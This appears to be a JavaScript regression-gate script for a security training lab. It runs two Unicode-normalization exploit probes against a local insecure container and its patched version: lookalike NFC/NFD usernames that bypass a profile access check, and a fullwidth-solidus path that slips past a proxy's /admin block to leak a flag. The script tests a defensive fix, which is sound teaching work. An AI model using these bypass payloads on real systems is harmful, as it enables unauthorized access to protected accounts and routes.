// M3 regression gate: one-command differential proof for lab04.
//
// Brings up the insecure victim and the secure defense in turn on the SAME port
// (5004, LAB_MODE flip) and runs the same two probes against each:
//   CP1 (U-ACL-001) — lookalike usernames bypass the profile ACL after a
//                      canonical lookup.
//   CP2 (U-SCENARIO-001) — a fullwidth-solidus docs path the proxy allows is
//                      normalized by the app into the protected scholarship
//                      review route, leaking the training flag.
// It asserts both exploits leak on the insecure victim and neither leaks on the
// secure defense — the "before / after patched" contrast the lab demonstrates.
// Evidence is written fresh per run to evidence/<target>/; the gate verifies the
// live /health mode before probing so a stale container from a prior run cannot
// false-pass.

import { execFile } from 'node:child_process';
import { mkdir, writeFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { dirname, join, resolve } from 'node:path';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);
const labRoot = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const BASE_URL = 'http://127.0.0.1:5004';
const FLAG = 'FLAG{unicode_scholarship_review_route_mismatch}';

// Same host/port for both targets; only LAB_MODE differs (compose override).
const matrix = [
    { target: 'insecure', mode: 'insecure', composeArgs: ['-f', 'docker-compose.yml'], expectLeak: true },
    { target: 'secure', mode: 'secure', composeArgs: ['-f', 'docker-compose.yml', '-f', 'docker-compose.secure.yml'], expectLeak: false }
];

// Spawn without throwing on non-zero exit so we can inspect output ourselves.
// maxBuffer is raised well above the 1 MiB default: a cold `docker compose up
// --build` (image build + `npm ci`) emits far more than 1 MiB on stderr, and
// hitting the default would make Node kill the compose child mid-bring-up — the
// exact first-run-on-a-fresh-clone case M3 exists to make reproducible.
function run(command, args) {
    return execFileAsync(command, args, { cwd: labRoot, maxBuffer: 64 * 1024 * 1024 }).then(
        ({ stdout, stderr }) => ({ code: 0, stdout, stderr }),
        (error) => ({ code: error.code ?? 1, stdout: error.stdout ?? '', stderr: error.stderr ?? '' })
    );
}

const composeDown = (composeArgs) =>
    run('docker', ['compose', ...composeArgs, 'down', '-v', '--remove-orphans']);

const composeUp = (composeArgs) =>
    run('docker', ['compose', ...composeArgs, 'up', '-d', '--build', '--force-recreate']);

// Freshness guard: wait until /health reports the mode THIS target expects, so a
// leftover container in the other mode cannot satisfy the probe.
async function waitForMode(expectMode, retries = 40) {
    for (let attempt = 0; attempt < retries; attempt += 1) {
        try {
            const response = await fetch(`${BASE_URL}/health`);
            if (response.ok) {
                const body = await response.json();
                if (body.mode === expectMode) return;
            }
        } catch {
            // proxy/app not up yet
        }
        await new Promise((wake) => setTimeout(wake, 1000));
    }
    throw new Error(`victim did not report mode=${expectMode} within the wait window`);
}

function form(fields) {
    const body = new URLSearchParams(fields).toString();
    return { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body };
}

async function readJson(response) {
    const text = await response.text();
    try {
        return { text, json: JSON.parse(text) };
    } catch {
        return { text, json: null };
    }
}

// CP1: two visually identical usernames (NFC composed vs NFD decomposed) collide
// on the canonical key. On the insecure victim the raw ACL passes for the session
// user but the canonical profile lookup returns the OTHER account.
async function probeCp1() {
    const userA = 'caf\u00e9';        // U+0063 U+0061 U+0066 U+00E9        (NFC composed)
    const userB = 'cafe\u0301';       // U+0063 U+0061 U+0066 U+0065 U+0301  (NFD decomposed)

    await fetch(`${BASE_URL}/api/register`, form({ username: userA, password: 'first', displayName: 'CP1 First' }));
    const login = await fetch(`${BASE_URL}/api/login`, form({ username: userA, password: 'first' }));
    const cookie = (login.headers.get('set-cookie') || '').split(';')[0];
    await fetch(`${BASE_URL}/api/register`, form({ username: userB, password: 'second', displayName: 'CP1 Second' }));

    const profile = await fetch(`${BASE_URL}/api/profile/${encodeURIComponent(userA)}`, {
        headers: { Cookie: cookie }
    });
    const { json } = await readJson(profile);
    const acl = (json && json.acl) || {};
    const observedLeak = acl.bypassedCanonicalProfile === true && acl.returnedUsername !== acl.sessionUsername;

    return {
        name: 'CP1 / U-ACL-001',
        request: `login=${userA} then GET /api/profile/${encodeURIComponent(userA)}`,
        acl,
        account: (json && json.account) || null,
        observedLeak
    };
}

// CP2: proxy blocks literal /admin, but the fullwidth solidus %EF%BC%8F is not
// literal "/" so it passes the proxy; the app decodes + normalizes it into
// /admin/scholarship-review, leaking the flag on the insecure victim.
async function probeCp2() {
    const response = await fetch(`${BASE_URL}/docs/%EF%BC%8Fadmin/scholarship-review`);
    const { text, json } = await readJson(response);
    const observedLeak = text.includes(FLAG);

    return {
        name: 'CP2 / U-SCENARIO-001',
        request: 'GET /docs/%EF%BC%8Fadmin/scholarship-review',
        status: response.status,
        routeError: (json && json.route && json.route.error) || null,
        flagPresent: observedLeak,
        observedLeak
    };
}

async function runTarget({ target, mode, composeArgs, expectLeak }) {
    let cp1;
    let cp2;
    await composeDown(composeArgs);
    try {
        await composeUp(composeArgs);
        await waitForMode(mode);

        const timestamp = new Date().toISOString();
        cp1 = await probeCp1();
        cp2 = await probeCp2();

        const evidenceDir = join(labRoot, 'evidence', target);
        await mkdir(evidenceDir, { recursive: true });
        await writeFile(join(evidenceDir, 'cp1.json'), JSON.stringify({ timestamp, target, mode, expectLeak, ...cp1 }, null, 2));
        await writeFile(join(evidenceDir, 'cp2.json'), JSON.stringify({ timestamp, target, mode, expectLeak, ...cp2 }, null, 2));
    } finally {
        // Always tear this target down, even if bring-up or a probe threw, so a
        // failure never leaves containers holding port 5004 for the next target.
        await composeDown(composeArgs);
    }

    const cp1Pass = cp1.observedLeak === expectLeak;
    const cp2Pass = cp2.observedLeak === expectLeak;
    return { target, expectLeak, cp1, cp2, cp1Pass, cp2Pass, pass: cp1Pass && cp2Pass };
}

async function main() {
    const results = [];
    for (const entry of matrix) {
        process.stdout.write(`\n=== target: ${entry.target} (expectLeak=${entry.expectLeak}) ===\n`);
        results.push(await runTarget(entry));
    }

    process.stdout.write('\n===== Lab04 M3 differential regression gate =====\n');
    process.stdout.write('target    | CP1 leak/expect | CP2 leak/expect | verdict\n');
    for (const r of results) {
        process.stdout.write(
            `${r.target.padEnd(9)} | ${String(r.cp1.observedLeak).padEnd(5)}/${String(r.expectLeak).padEnd(7)} | ` +
            `${String(r.cp2.observedLeak).padEnd(5)}/${String(r.expectLeak).padEnd(7)} | ${r.pass ? 'PASS' : 'FAIL'}\n`
        );
    }

    const allPass = results.every((r) => r.pass);
    process.stdout.write(`\n${allPass ? 'GATE PASS' : 'GATE FAIL'} — evidence in evidence/{insecure,secure}/\n`);
    process.exit(allPass ? 0 : 1);
}

main().catch((error) => {
    process.stderr.write(`gate error: ${error.stack || error.message}\n`);
    process.exit(1);
});
